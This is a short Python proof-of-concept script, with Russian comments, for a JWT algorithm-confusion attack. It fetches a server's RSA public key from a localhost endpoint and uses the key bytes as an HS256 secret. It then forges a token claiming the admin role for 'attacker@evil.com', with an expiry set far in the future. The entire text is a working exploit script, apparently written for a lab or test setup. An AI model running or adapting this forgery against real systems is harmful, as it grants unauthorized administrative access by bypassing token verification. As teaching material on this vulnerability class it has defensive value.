import jwt
import requests
import base64

# 1. Получаем публичный ключ в DER (бинарный)
resp = requests.get('http://localhost:5000/api/public-key')
data = resp.json()
der_b64 = data['der_b64']
key_bytes = base64.b64decode(der_b64)   # это и будет HMAC-секрет

# 2. Формируем payload с правами admin
payload = {
    "sub": "attacker@evil.com",
    "role": "admin",
    "iat": 1234567890,
    "exp": 9999999999
}

# 3. Подписываем HS256, используя DER-байты как секрет
confused_token = jwt.encode(payload, key_bytes, algorithm='HS256')

print("🔓 Algorithm Confusion Token:")
print(confused_token)